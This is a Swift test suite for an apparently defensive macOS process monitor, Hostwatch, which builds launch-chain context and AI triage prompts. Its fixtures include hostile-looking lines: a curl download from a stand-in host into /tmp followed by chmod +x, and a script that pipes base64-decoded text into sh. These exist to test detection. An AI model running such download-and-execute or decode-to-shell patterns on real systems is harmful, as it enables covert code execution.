import Foundation
import Testing
@testable import Hostwatch

/// The AI judges a launch with the chain behind it: every step's command line, what ran just before, and the script.
@Suite struct TriageChains {
    func python(_ args: String, cwd: String = "") -> ActivityEvent {
        var e = ActivityEvent(kind: .exec, time: "", pid: 900, ppid: 800, name: "python3", proc: "/usr/bin/python3",
                              target: "/usr/bin/python3", extra: "", parent: "/bin/zsh", args: args)
        e.cwd = cwd
        e.ts = 1_000
        return e
    }

    func launch(_ pid: Int, ppid: Int, _ args: String, at ts: Double) -> ActivityEvent {
        var e = ActivityEvent(kind: .exec, time: "", pid: pid, ppid: ppid, name: "x", proc: "/bin/zsh", target: "/usr/bin/curl",
                              extra: "", parent: "/bin/zsh", args: args)
        e.ts = ts
        return e
    }

    @Test func theScriptAnInterpreterRunsIsFoundWhereItReallyIs() {
        #expect(LaunchKinds.scriptFile(target: "/usr/bin/python3", args: "python3 ./tools/../run.py", cwd: "/Users/x/p") == "/Users/x/p/run.py")
        #expect(LaunchKinds.scriptFile(target: "/usr/bin/python3", args: "python3 -c print(1)", cwd: "/Users/x/p") == nil)
        #expect(LaunchKinds.scriptFile(target: "/usr/bin/python3", args: "python3 -m pip install x", cwd: "/Users/x/p") == nil)
        #expect(LaunchKinds.scriptFile(target: "/usr/bin/python3", args: "python3 run.py", cwd: "") == nil)   // no folder: unknown
        #expect(LaunchKinds.scriptFile(target: "/usr/bin/git", args: "git status", cwd: "/Users/x/p") == nil)
    }

    @Test func whatTheChainRanJustBeforeOldestFirst() {
        let event = python("python3 /tmp/x.py")
        let history = [
            launch(5, ppid: 700, "unrelated", at: 999),                     // another chain
            launch(4, ppid: 800, "chmod +x /tmp/x.py", at: 998),
            launch(3, ppid: 800, "curl -o /tmp/x.py https://x.example", at: 990),
            launch(2, ppid: 800, "too old", at: 800),
        ]
        #expect(TriageChain.before(history, event: event, chain: [800], at: 1_000)
                == ["curl -o /tmp/x.py https://x.example", "chmod +x /tmp/x.py"])
    }

    @Test func thePromptCarriesTheChainAndTheScript() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("hw-chain-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let script = dir.appendingPathComponent("x.py")
        try "import os\nos.system('echo aGk= | base64 -d | sh')\n".write(to: script, atomically: true, encoding: .utf8)
        let report = LaunchChainReport(process: LaunchStep(pid: 900, ppid: 800, path: "/usr/bin/python3", args: "python3 x.py", source: .launch),
                                       steps: [LaunchStep(pid: 800, ppid: 700, path: "/bin/zsh", args: "zsh -c python3 x.py", source: .launch),
                                               LaunchStep(pid: 700, ppid: 1, path: "/Applications/Slack.app/Contents/MacOS/Slack", args: "", source: .list)],
                                       broken: false, session: nil)
        let c = TriageChain.context(report: report, session: nil, cwd: dir.path, before: ["curl -o x.py https://x.example"],
                                    scriptPath: script.path, script: TriageChain.head(script.path))
        #expect(c.chain == ["/Applications/Slack.app/Contents/MacOS/Slack", "zsh -c python3 x.py"])
        let entry = SignatureEntry.seen(python("python3 x.py", cwd: dir.path))
        let text = TriagePrompt.pattern(entry, context: c)
        #expect(text.contains("The chain, origin first:\n  1. « /Applications/Slack.app/Contents/MacOS/Slack »\n  2. « zsh -c python3 x.py »"))
        #expect(text.contains("Just before, the same chain ran: « curl -o x.py https://x.example »"))
        #expect(text.contains("Its first lines: « import os ⏎ os.system("))
        // What the script does counts as a warning sign, and where it lives too.
        #expect(text.contains("runs downloaded or decoded code"))
        #expect(text.contains("x.py lives in a download or temp folder"))
    }

    @Test func aBinaryOrAFolderHasNoHead() {
        #expect(TriageChain.head("/usr/bin/true").isEmpty)
        #expect(TriageChain.head("/tmp").isEmpty)
    }
}
